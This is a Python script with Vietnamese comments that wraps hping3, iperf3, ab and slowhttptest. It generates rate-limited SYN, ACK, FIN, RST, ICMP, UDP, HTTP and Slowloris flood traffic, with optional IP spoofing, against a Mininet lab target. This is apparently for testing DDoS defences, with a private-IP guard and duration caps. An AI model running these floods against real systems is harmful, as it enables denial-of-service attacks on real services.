"""
attack_lab.py — Vỏ gọi công cụ CHUẨN để sinh traffic tấn công TRONG LAB.

KHÔNG tự viết công cụ flood hiệu năng cao. File này chỉ dựng câu lệnh cho các
công cụ phổ biến (hping3, iperf3) với:
  - rào an toàn: đích phải là IP lab private (safety.assert_lab_target),
  - giới hạn rate và thời lượng bắt buộc,
  - chỉ dùng để KIỂM THỬ hệ thống phòng thủ trong Mininet cô lập.

SYN flood  -> hping3 -S (rate giới hạn bằng --interval)
UDP flood  -> hping3 --udp với payload cố định, rate = mbps quy ra gói/giây.
              (iperf3 vẫn dùng được qua --udp-tool iperf3, nhưng 1 iperf3
              server chỉ nhận 1 client một lúc -> nhiều host tấn công cùng
              lúc sẽ bị từ chối, nên mặc định dùng hping3.)

Nếu công cụ chưa cài, in hướng dẫn thay vì chạy. Mọi tham số rate phải do người
dùng đặt rõ, không có chế độ "flood tối đa".

Ví dụ (chạy trên host tấn công trong Mininet):
  python3 traffic/attack_lab.py --type syn --server 10.0.0.100 --pps 2000 --duration 60
  python3 traffic/attack_lab.py --type udp --server 10.0.0.100 --mbps 8 --duration 60
"""
import argparse
import shutil
import subprocess
import sys

from safety import assert_lab_target


def run_syn(server, pps, duration, port, spoof=False):
    if shutil.which("hping3") is None:
        print("Chưa cài hping3. Cài: sudo apt-get install hping3")
        return 1
    # interval micro giây = 1e6 / pps -> giới hạn tốc độ (không flood tối đa)
    interval_us = max(1, int(1_000_000 / max(1, pps)))
    # 'timeout' chặn cứng thời lượng: hping3 -i uX thường chậm hơn danh
    # nghĩa, nếu dùng -c (số gói) thì tấn công kéo dài quá pha -> lệch nhãn.
    cmd = ["timeout", str(int(duration)), "hping3", "-S", "-p", str(port),
           "-i", "u%d" % interval_us] + (["--rand-source"] if spoof else []) + [server]
    print("[attack:syn] rate~%d pps, %ds ->" % (pps, duration), " ".join(cmd))
    return subprocess.call(cmd, stdout=subprocess.DEVNULL)


def run_udp_hping(server, mbps, duration, port, payload=1000, spoof=False):
    if shutil.which("hping3") is None:
        print("Chưa cài hping3. Cài: sudo apt-get install hping3")
        return 1
    # mỗi gói ~ payload + 42 byte header (UDP+IP+Ethernet)
    pps = max(1, int(mbps * 1e6 / 8 / (payload + 42)))
    interval_us = max(1, int(1_000_000 / pps))
    cmd = ["timeout", str(int(duration)), "hping3", "--udp", "-p", str(port),
           "-d", str(payload), "-i", "u%d" % interval_us] + \
        (["--rand-source"] if spoof else []) + [server]
    print("[attack:udp] trần %dMbps (~%d pps), %ds ->" % (mbps, pps, duration),
          " ".join(cmd))
    return subprocess.call(cmd, stdout=subprocess.DEVNULL)


def run_udp(server, mbps, duration, port):
    if shutil.which("iperf3") is None:
        print("Chưa cài iperf3. Cài: sudo apt-get install iperf3")
        print("Lưu ý: server chạy 'iperf3 -s -p %d' trước." % port)
        return 1
    cmd = ["iperf3", "-c", server, "-u", "-b", "%dM" % mbps,
           "-t", str(int(duration)), "-p", str(port)]
    print("[attack:udp] trần %dMbps, %ds ->" % (mbps, duration), " ".join(cmd))
    return subprocess.call(cmd)


# ---- Mở rộng: thêm ACK/FIN/RST/ICMP (L3-4) và HTTP/Slow (L7) ----
def run_hping(kind, server, duration, pps, port, spoof=False):
    """ACK/FIN/RST flood (L4) và ICMP flood (L3) qua hping3, giới hạn rate."""
    if shutil.which("hping3") is None:
        print("Chưa cài hping3. Cài: sudo apt-get install hping3")
        return 1
    flag = {"ack": ["-A"], "fin": ["-F"], "rst": ["-R"], "icmp": ["--icmp"]}[kind]
    interval_us = max(1, int(1_000_000 / max(1, pps)))
    cmd = ["timeout", str(int(duration)), "hping3"] + flag
    if kind != "icmp":
        cmd += ["-p", str(port)]
    cmd += ["-i", "u%d" % interval_us] + (["--rand-source"] if spoof else []) + [server]
    print("[attack:%s] rate~%d pps, %ds ->" % (kind, pps, duration), " ".join(cmd))
    return subprocess.call(cmd, stdout=subprocess.DEVNULL)


def run_http(server, duration, conc, port):
    """HTTP GET flood (L7). Ưu tiên ApacheBench (ab); thiếu thì dùng urllib."""
    url = "http://%s:%d/" % (server, port)
    if shutil.which("ab"):
        cmd = ["timeout", str(int(duration) + 5), "ab", "-t", str(int(duration)),
               "-c", str(conc), "-n", "100000000", url]
        print("[attack:http] ab -c %d, %ds -> %s" % (conc, duration, url))
        return subprocess.call(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    print("[attack:http] (ab chưa có) dùng urllib, %d luồng, %ds" % (conc, duration))
    code = ("import time,threading,urllib.request\n"
            "u=%r;end=time.time()+%d\n"
            "def w():\n  while time.time()<end:\n    try:urllib.request.urlopen(u,timeout=2).read()\n    except Exception:pass\n"
            "ts=[threading.Thread(target=w,daemon=True) for _ in range(min(%d,500))]\n"
            "[t.start() for t in ts]\ntime.sleep(%d)\n" % (url, int(duration), conc, int(duration)))
    return subprocess.call([sys.executable, "-c", code])


def run_slow(server, duration, conc, port):
    """Tấn công chậm (Slowloris) L7 — băng thông thấp, giữ kết nối dở dang."""
    if shutil.which("slowhttptest") is None:
        print("Chưa cài slowhttptest. Cài: sudo apt-get install slowhttptest")
        return 1
    cmd = ["timeout", str(int(duration) + 5), "slowhttptest", "-c", str(conc),
           "-H", "-i", "10", "-r", "200", "-t", "GET",
           "-u", "http://%s:%d/" % (server, port), "-l", str(int(duration))]
    print("[attack:slow] slowhttptest -c %d, %ds" % (conc, duration))
    return subprocess.call(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--type", choices=["syn", "ack", "fin", "rst", "udp", "icmp",
                                       "http", "slow"], required=True)
    ap.add_argument("--server", required=True)
    ap.add_argument("--duration", type=float, required=True)
    ap.add_argument("--pps", type=int, default=2000, help="syn/ack/fin/rst/icmp: gói/giây (trần)")
    ap.add_argument("--mbps", type=int, default=8, help="udp: Mbps trần")
    ap.add_argument("--conc", type=int, default=200, help="http/slow: số kết nối đồng thời")
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--udp-tool", choices=["hping3", "iperf3"], default="hping3")
    ap.add_argument("--spoof", action="store_true",
                    help="giả mạo IP nguồn ngẫu nhiên (hping3 --rand-source). Chỉ "
                         "dùng trong Mininet cô lập: phản hồi tới IP giả bị switch drop")
    args = ap.parse_args()
    assert_lab_target(args.server)
    if args.duration <= 0 or args.duration > 600:
        sys.exit("duration phải trong (0, 600] giây.")

    if args.type == "syn":
        sys.exit(run_syn(args.server, args.pps, args.duration, args.port, args.spoof))
    elif args.type in ("ack", "fin", "rst", "icmp"):
        sys.exit(run_hping(args.type, args.server, args.duration, args.pps, args.port, args.spoof))
    elif args.type == "http":
        sys.exit(run_http(args.server, args.duration, args.conc, args.port))
    elif args.type == "slow":
        sys.exit(run_slow(args.server, args.duration, args.conc, args.port))
    else:  # udp
        if args.udp_tool == "hping3":
            sys.exit(run_udp_hping(args.server, args.mbps, args.duration, args.port,
                                   spoof=args.spoof))
        sys.exit(run_udp(args.server, args.mbps, args.duration, args.port))


if __name__ == "__main__":
    main()
